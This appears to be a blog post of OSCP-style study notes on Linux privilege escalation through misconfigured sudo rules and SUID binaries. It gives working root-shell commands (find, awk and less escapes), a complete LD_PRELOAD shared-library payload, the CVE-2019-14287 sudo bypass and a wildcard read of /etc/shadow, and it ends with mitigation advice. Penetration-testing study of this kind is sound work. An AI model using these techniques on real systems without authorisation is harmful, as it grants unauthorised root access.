---
lang: en
title: "Sudo and SUID: read the rule before looking for an exploit"
date: 2026-12-27 10:30:00 +0100
categories: [OSCP Notes, Privilege Escalation]
tags: [oscp, linux, privilege-escalation, sudo, suid]
description: "What each line of sudo -l allows, which SUID binaries deserve attention, and why a PATH hijack often fails."
---

## When to use this

With a shell on Linux, among the very first checks. These two mechanisms exist to give rights, so a mistake in their setup is not a vulnerability to exploit but a permission to use.

## Quick commands

```bash
id
sudo -l
sudo --version | head -1
find / -perm -4000 -type f -exec ls -l {} + 2>/dev/null
getcap -r / 2>/dev/null
```

Run `sudo -l` again each time you find a password or change user: the answer is different for each account.

## How it works

### Reading sudo -l

```text
User lab may run the following commands on srv01:
    env_keep+=LD_PRELOAD
    (root) NOPASSWD: /usr/bin/find
    (www-data) /usr/bin/python3 /opt/app/report.py
    (ALL, !root) /bin/bash
```

| Line | What it means |
|---|---|
| `(root) NOPASSWD: /usr/bin/find` | runs as root, without a password: look for the binary on GTFOBins |
| `(www-data) ... report.py` | runs as another user. Can you modify the script, its folder or a module it imports? |
| `env_keep+=LD_PRELOAD` | your variable reaches the root process |
| `(ALL, !root)` | anyone but root. On sudo before 1.8.28, `sudo -u#-1` gets around it (CVE-2019-14287) |

Many everyday programs can start another one. From `less`, type `!/bin/sh`:

```bash
sudo find . -maxdepth 0 -exec /bin/sh \;
sudo awk 'BEGIN {system("/bin/sh")}'
sudo less /etc/hosts
```

A wildcard in the rule widens it a lot: `/usr/bin/cat /var/log/*` also accepts `/var/log/../../etc/shadow`.

### LD_PRELOAD

If the variable is kept, a library loaded before the program runs as root:

```c
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) static void init(void) {
    unsetenv("LD_PRELOAD");
    setresuid(0, 0, 0);
    execl("/bin/bash", "bash", NULL);
}
```

```bash
gcc -fPIC -shared -o /tmp/x.so x.c
sudo LD_PRELOAD=/tmp/x.so /usr/bin/find
```

This does **not** work on a SUID binary: the loader ignores the variable in that case.

### SUID: sort before searching

`passwd`, `su`, `mount` or `sudo` are SUID everywhere. What matters is what a package did not install:

```bash
dpkg -S /usr/local/bin/backup
strings /usr/local/bin/backup | grep -E "^[a-z]+ |system|exec"
ltrace /usr/local/bin/backup 2>&1 | grep -E "system|exec|setuid"
strace -f -e trace=openat,execve /usr/local/bin/backup 2>&1 | grep ENOENT
```

Three questions on an in-house binary:

1. Does it call a command **without its full path**? Your `PATH` may decide which one runs.
2. Does it load a **missing library** from a folder you can write to?
3. Does it take a file name and read or write it as root?

### Why the PATH hijack sometimes fails

The program often calls `system()`, which goes through `/bin/sh`. If the real and effective identities differ, Bash and the recent versions of Dash drop the privileges. The hijack then runs your command, but as you. It works when the program calls `setuid(0)` first, which `ltrace` shows.

It is also **your** `PATH` only if **you** start the program. In a root scheduled task, root's `PATH` applies.

## Common mistakes

- **`bash` without `-p`.** A SUID copy of Bash gives up its rights without this option. Check `euid=0` with `id`.
- **SUID on a script.** Linux ignores this bit on scripts.
- **Compiling an exploit too early.** Read the version, then the package's changelog: distributions fix flaws without changing the main number.
- **`secure_path` forgotten.** With this option, on by default on Debian, sudo replaces your `PATH`.

## Detection and mitigation

- In `sudoers`, give full paths and fixed arguments, without wildcards, and avoid editors, pagers and interpreters.
- Use `NOEXEC` when a program must not start another one.
- Remove unnecessary SUID bits, mount `/tmp` and `/home` with `nosuid`, and follow changes with a list of reference.
- Update sudo: 1.9.17p1 fixes CVE-2025-32462 and CVE-2025-32463.

## References

- [GTFOBins](https://gtfobins.github.io/)
- [sudo: security advisories](https://www.sudo.ws/security/advisories/)
- [MITRE ATT&CK T1548: Abuse Elevation Control Mechanism](https://attack.mitre.org/techniques/T1548/)
